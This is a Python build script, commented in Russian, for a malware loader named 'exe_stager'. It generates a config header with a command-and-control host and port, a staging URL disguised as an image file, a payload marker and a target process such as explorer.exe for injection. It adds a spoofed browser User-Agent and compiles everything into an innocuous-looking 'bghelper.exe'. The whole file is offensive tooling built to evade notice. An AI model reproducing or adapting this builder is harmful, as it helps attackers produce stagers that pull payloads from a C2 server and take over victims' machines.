#!/usr/bin/env python3
"""Сборка лоадера (exe_stager).

Скрипт делает всё в один заход:
  1. генерирует Utils/config.h из шаблона Utils/config.h.in (плейсхолдеры);
  2. запускает debug_build.bat (clang-cl + lld-link) и получает bghelper.exe.

Примеры:
  python build.py                                   # дефолтные значения
  python build.py --host 10.0.0.5 --port 443 --secure false
  python build.py --target RuntimeBroker.exe --path /test.jpg
  python build.py --config-only                     # только config.h, без сборки
  python build.py --out agent.exe                   # другое имя результата
"""

import argparse
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))

# значения по умолчанию совпадают с gen_config.py
DEFAULTS = {
    "HOST":   "192.168.0.104",
    "PORT":   "8443",
    "SECURE": "true",
    "PATH":   "/img/logo.jpg",
    "MARKER": "<<PAYLOAD>>",
    "TARGET": "explorer.exe",
    "UA":     "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
}


def generate_config(values, out_path):
    template = os.path.join(HERE, "Utils", "config.h.in")
    if not os.path.exists(template):
        raise FileNotFoundError(f"template not found: {template}")

    with open(template, "r", encoding="utf-8") as f:
        content = f.read()

    for key, val in values.items():
        if "{{" + key + "}}" not in content:
            print(f"[!] warning: placeholder {{{{{key}}}}} not present in template")
        content = content.replace("{{" + key + "}}", val)

    if "{{" in content:
        raise ValueError("unfilled placeholders remain in template")

    if not os.path.isdir(os.path.dirname(out_path)):
        os.makedirs(os.path.dirname(out_path), exist_ok=True)

    with open(out_path, "w", encoding="utf-8") as f:
        f.write(content)

    print(f"[+] config generated: {out_path}")
    for key in ("HOST", "PORT", "SECURE", "PATH", "MARKER", "TARGET"):
        print(f"    {key:6s} = {values[key]}")


def run_build(out_name):
    bat = os.path.join(HERE, "debug_build.bat")
    if not os.path.exists(bat):
        raise FileNotFoundError(f"build script not found: {bat}")

    env = os.environ.copy()
    env["BUILD_OUT_NAME"] = out_name
    env["NO_PAUSE"] = "1"

    print(f"\n[*] Running {os.path.basename(bat)} ...")
    # /c — выполнить и вернуть управление; cwd — папка проекта
    proc = subprocess.run(["cmd", "/c", bat], cwd=HERE, env=env)
    return proc.returncode


def main() -> int:
    p = argparse.ArgumentParser(description="Build loader (exe_stager)")
    p.add_argument("--host",   default=DEFAULTS["HOST"],   help="C2 host")
    p.add_argument("--port",   default=DEFAULTS["PORT"],   help="C2 port")
    p.add_argument("--secure", default=DEFAULTS["SECURE"], choices=["true", "false"],
                   help="HTTPS (true/false)")
    p.add_argument("--path",   default=DEFAULTS["PATH"],   help="staging endpoint path")
    p.add_argument("--marker", default=DEFAULTS["MARKER"], help="payload marker")
    p.add_argument("--target", default=DEFAULTS["TARGET"], help="target process name")
    p.add_argument("--ua",     default=DEFAULTS["UA"],     help="User-Agent")
    p.add_argument("--config", default=os.path.join(HERE, "Utils", "config.h"),
                   help="output config.h path")
    p.add_argument("--out",    default="bghelper.exe",     help="output exe name")
    p.add_argument("--config-only", action="store_true",
                   help="only generate config.h, skip compilation")
    args = p.parse_args()

    values = {
        "HOST":   args.host,
        "PORT":   args.port,
        "SECURE": args.secure,
        "PATH":   args.path,
        "MARKER": args.marker,
        "TARGET": args.target,
        "UA":     args.ua,
    }

    try:
        generate_config(values, args.config)
    except Exception as e:
        print(f"[-] config generation FAILED: {e}", file=sys.stderr)
        return 1

    if args.config_only:
        print("[+] config-only: skipping build")
        return 0

    try:
        rc = run_build(args.out)
    except Exception as e:
        print(f"[-] build FAILED: {e}", file=sys.stderr)
        return 1

    if rc != 0:
        print(f"[-] build FAILED (exit {rc})", file=sys.stderr)
        return rc

    print("\n[+] build OK")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())